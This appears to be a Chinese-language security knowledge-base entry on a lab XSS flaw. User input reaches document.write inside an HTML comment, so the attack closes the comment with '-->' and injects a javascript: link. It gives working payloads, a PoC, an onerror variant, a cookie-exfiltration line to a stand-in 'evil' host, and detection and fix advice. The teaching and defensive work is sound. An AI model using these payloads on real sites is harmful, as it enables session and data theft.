---
id: web-generic-xss-document-write-html-comment-breakout-javascript-href
title: document.write 注释包裹型 XSS：JS 字符串双引号被转义时从 HTML 注释层闭合，注入 javascript 伪协议链接执行
type: scenario
domain: web
path: web/generic/xss
technique: xss-document-write-comment-breakout-javascript-href
aliases:
- document.write 注释闭合
- HTML 注释注入 javascript 伪协议
- 引号被转义 XSS
- XSSed Level3
- hidden input 改 text 控制参数
- 避开 </script> 的注入
tags:
- xss
- document-write
- html-comment
- javascript-protocol
- filter-bypass
- dom
- reflected-xss
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V775
  verified_at: '2026-11-14T18:06:30+08:00'
  notes: 已对照原文核对（0图）：Level3 PHP 源码（仅转义双引号、document.write("<!-- "+q+"-->")）、hidden input 改 text、payload id=--><a href=javascript:alert(1);>click</a><!-- 及读 creditcard 版本与原文完全一致；JS 字符串无法闭合改走 HTML 注释层、不能用 </script> 的解释正确。修正示例：最终 HTML 拼接行尾由 <!-- ---> 改为与 document.write 实际输出一致的 <!---->。查重：与 javascript-context-injection/scriptless/throw-onerror/document.write iframe 等仅 related，非同链，保留。Level1/2/4 跳过判断成立（基础载体或已覆盖）。未验证点：原文无截图，未本地复现。
---

## 一句话结论

当反射点经 `document.write("<!-- " + q + "-->")` 被包裹进 HTML 注释、且后端只对 `"` 做了转义（无法闭合 JS 字符串）时，无需闭合脚本字符串：用 `-->` 从 HTML 解析层提前结束注释，注入一个 `<a href=javascript:alert(...)>click</a>` 链接再 `<!--` 把后文注释掉，用户点击即执行代码；因整段处于 `<script>` 文本中，不能使用 `</script>`（会破坏脚本上下文），`javascript:` 伪协议是更稳的交付方式。

## 原理

- **sink 形态**：页面代码为
  ```php
  $id = str_replace('"', '\"', $_GET['id']);   // 只转义双引号
  ...
  <script type="text/javascript">
  var q = "$id";
  document.write("<!-- " + q + "-->");
  </script>
  ```
  攻击者的输入进入 JS 字符串 `q`，再被 `document.write` 写成 HTML 注释内容。
- **两层解析顺序**：HTML 解析器先解析文档结构，`<script>` 元素的文本交给 JS 引擎执行；`document.write` 在解析期间把字符串作为 HTML 写回文档。于是写在注释里的内容会在下一次 HTML 解析时被处理——`-->` 对 HTML 解析器是注释结束符，对 JS 字符串毫不知情；一旦注释被提前闭合，后续的 `<a href=javascript:...>` 就变成活动 HTML 元素。
- **为什么不能闭合 JS 字符串**：`$id` 中的 `"` 被转义为 `\"`，`var q = "a\"...";` 仍然是一个完整字符串；因此不能走常规的 `"; alert(1);//` 路线，只能利用 document.write 产生的 HTML 层。
- **为什么不用 `</script>`**：整个 payload 位于 `<script>` 的文本内容里，出现 `</script>` 会让浏览器提前结束脚本元素，导致后半段代码变成 HTML 文本而非执行流（页面结构错乱）；`javascript:` 伪协议的 `<a>` 标签则完全在 HTML 层生效。
- **闭合尾部**：payload 末尾补 `<!--` 把源码里 document.write 剩余输出的 `-->` 之前内容吸进注释，保证注释配对、页面语法不乱。
- **hidden 参数控制**：靶场表单里 `id` 以 `hidden` input 提交（默认值 123），把前端 `<input type="hidden" name="id" value="123">` 改成 `type="text"` 即可在页面上直接输入 payload（或直接用 Burp/请求构造）。
- **读取页面数据**：同页其他字段（如 `#creditcard`）在服务端被严格正则过滤，但一旦任意一处可控输入能注入，严格过滤的字段内容仍可被同页 JS 读取（`document.getElementById('creditcard').innerHTML`），说明 XSS 的「木桶效应」。

## 触发条件

- 反射点被拼进 `document.write` 的 HTML 注释/long 文本参数（形如 `<!-- ... -->`）。
- 后端仅转义双引号（或同类 JS 字符串防护），但未对 `-->`、`<`、`>` 做实体编码。
- 页面无 CSP 禁止内联脚本与 `javascript:` 导航；payload 需要用户点击链接触发（或改用事件型标签自动触发，若标签与事件未被过滤）。
- 参数本身可被提交（hidden 字段改为 text 或直接构造请求）。

## 利用步骤

1. 观察回显：确认输入落在 `document.write("<!-- ... -->")` 的注释中，且 `"` 被转义、`<`/`>` 是否可用。
2. 构造 HTML 注释闭合 payload：`--><a href=javascript:alert(1);>click</a><!--`，提交后点击链接验证弹窗。
3. 读取目标字段：把 `alert(1)` 换成 `alert(document.getElementById('creditcard').innerHTML)` 或外带代码（`new Image().src='//evil/?c='+document.cookie`）。
4. 若 `javascript:` 被拦，可在注释外注入事件型标签（`--><img src=x onerror=alert(1)><!--`）自动触发。
5. 前端为 hidden 字段时，改 `type="text"` 或直接构造请求提交。

## PoC

```html
<!-- 反射回显形态（服务端渲染） -->
<script type="text/javascript">
var q = "--><a href=javascript:alert(document.getElementById('creditcard').innerHTML);>click</a><!--";
document.write("<!-- " + q + "-->");
</script>

<!-- 最终 HTML 层效果：注释被 --> 闭合，a 标签生效，尾部 <!-- 重新开注释 -->
<!-- --><a href=javascript:alert(document.getElementById('creditcard').innerHTML);>click</a><!---->
```

```text
# 请求（id 字段）
id=--><a href=javascript:alert(1);>click</a><!--
# 点此 click 链接弹窗；读页面字段版本：
id=--><a href=javascript:alert(document.getElementById('creditcard').innerHTML);>click</a><!--
```

## 变体与关联

- 引号可闭合的常规路线：直接闭合 JS 字符串并注入语句/表达式，见 [[web-generic-xss-javascript-context-injection]]。
- script 标签/事件被过滤时改用 SVG、事件处理器与伪协议载体，见 [[web-generic-xss-scriptless-execution-vectors]]；javascript: URL 字符过滤的进阶绕过见 [[web-generic-xss-javascript-url-char-filter-throw-onerror-tostring]]。
- document.write 的其他注入面：写入字符串未做输出编码时可直接拼标签；写入 `href`/`src` 属性时可用 `javascript:`/`data:`。
- 边界：CSP `script-src 'self'`（无 unsafe-inline）会拦内联脚本与 `javascript:`；现代浏览器的 XSS Auditor 已移除但仍依赖输出编码；payload 依赖用户点击（或需可自动触发的事件标签）。

## 检测与防御

- 检测：请求参数中出现 `-->`、`<a href=javascript:`、`<!--` 等序列；页面自反射内容被写进注释/脚本上下文的模式。
- 修复：按上下文输出编码（HTML 实体、JS 字符串转义），不要依赖单字符替换；document.write 改 textContent 或参数化模板，避免把用户输入写入 HTML 字符串。
- 加固：部署 CSP `script-src 'self'` 禁内联与 `javascript:`；对反射参数做字符白名单；避免把不可信数据拼进 `document.write`。
